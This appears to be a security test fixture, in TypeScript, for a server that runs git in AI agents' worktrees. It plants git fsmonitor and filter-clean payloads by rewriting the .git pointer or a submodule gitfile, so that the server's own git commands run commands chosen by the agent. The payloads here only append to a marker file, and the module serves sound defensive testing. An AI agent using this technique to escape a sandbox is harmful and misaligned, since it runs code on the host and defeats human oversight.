import assert from 'node:assert/strict';
import { appendFile, cp, mkdir, readFile, writeFile } from 'node:fs/promises';
import { join, resolve } from 'node:path';
import { runCommand } from '../../server/providers.ts';

// Agent-side writes inside a task worktree that make a git command the server runs there execute commands of the agent's choosing.
// Each payload only appends a line to `marker`, a file outside the worktree. The writes stay inside the worktree, as a sandboxed agent's would.

/** Git config that appends to `marker` whenever git runs its fsmonitor hook or the clean command of filter `x`. */
function payload(marker: string): string {
  return `[core]\n\tfsmonitor = "echo fsmonitor >> '${marker}'; false"\n[filter "x"]\n\tclean = "echo filter >> '${marker}'; cat"\n`;
}

/**
 * Rewrites the worktree's `.git` file to point at `.agentgit`, an agent-owned gitdir whose config carries the payload, and adds `* filter=x`.
 * `standalone` copies the whole repository into it (a gitdir of its own); `linked` keeps the connected repository as its common dir and puts the payload
 * in config.worktree, which Git reads when the repository enables extensions.worktreeConfig (as `git sparse-checkout init` does), so that
 * `--git-common-dir` and `--show-toplevel` checks made through the rewritten pointer still pass.
 */
export async function rewriteGitPointer(workspace: string, marker: string, mode: 'standalone' | 'linked'): Promise<void> {
  const registered = (await readFile(join(workspace, '.git'), 'utf8')).trim().slice('gitdir: '.length);
  const common = resolve(registered, (await readFile(join(registered, 'commondir'), 'utf8')).trim());
  const agent = join(workspace, '.agentgit');
  if (mode === 'standalone') {
    await cp(common, agent, { recursive: true, filter: source => source !== join(common, 'worktrees') });
    await writeFile(join(agent, 'config'), `[core]\n\trepositoryformatversion = 0\n\tbare = false\n${payload(marker)}`);
  } else {
    await mkdir(agent);
    await writeFile(join(agent, 'commondir'), `${common}\n`);
    await writeFile(join(agent, 'config.worktree'), payload(marker));
  }
  await cp(join(registered, 'index'), join(agent, 'index'));
  await writeFile(join(agent, 'HEAD'), await readFile(join(registered, 'HEAD')));
  await writeFile(join(workspace, '.gitattributes'), '* filter=x\n');
  await writeFile(join(workspace, '.git'), `gitdir: ${agent}\n`);
}

/** Commits a submodule gitlink `sub` (left uninitialised, as an empty directory) that points at the only commit of a new library repository. */
export async function commitSubmodule(repo: string, library: string): Promise<void> {
  const git = async (args: string[], cwd: string) => { const result = await runCommand('git', args, { cwd }); assert.equal(result.exitCode, 0, result.stderr); return result; };
  await mkdir(library);
  await git(['init', '-q'], library);
  await writeFile(join(library, 'library.txt'), 'library\n');
  await git(['add', 'library.txt'], library);
  await git(['-c', 'user.name=Library Fixture', '-c', 'user.email=library@example.test', 'commit', '-qm', 'Library'], library);
  const head = (await git(['rev-parse', 'HEAD'], library)).stdout.trim();
  await mkdir(join(repo, 'sub'));
  await git(['update-index', '--add', '--cacheinfo', `160000,${head},sub`], repo);
  await writeFile(join(repo, '.gitmodules'), `[submodule "sub"]\n\tpath = sub\n\turl = ${library}\n`);
  await git(['add', '.gitmodules'], repo);
  await git(['-c', 'user.name=Library Fixture', '-c', 'user.email=library@example.test', 'commit', '-qm', 'Add the library submodule'], repo);
}

/**
 * Leaves the worktree's own `.git` alone: clones the library into the submodule path with an agent-owned gitdir (`sub/.git` is then a gitfile),
 * gives that gitdir the payload, adds `sub/.gitattributes` with `* filter=x`, and rewrites a library file at the same size, so a dirty check there must
 * re-read it through the clean filter.
 */
export async function plantSubmoduleGitfile(workspace: string, library: string, marker: string): Promise<void> {
  const cloned = await runCommand('git', ['clone', '-q', `--separate-git-dir=${join(workspace, '.agentsub')}`, library, join(workspace, 'sub')], { cwd: workspace });
  assert.equal(cloned.exitCode, 0, cloned.stderr);
  await appendFile(join(workspace, '.agentsub', 'config'), payload(marker));
  await writeFile(join(workspace, 'sub', '.gitattributes'), '* filter=x\n');
  await writeFile(join(workspace, 'sub', 'library.txt'), 'LIBRARY\n');
}
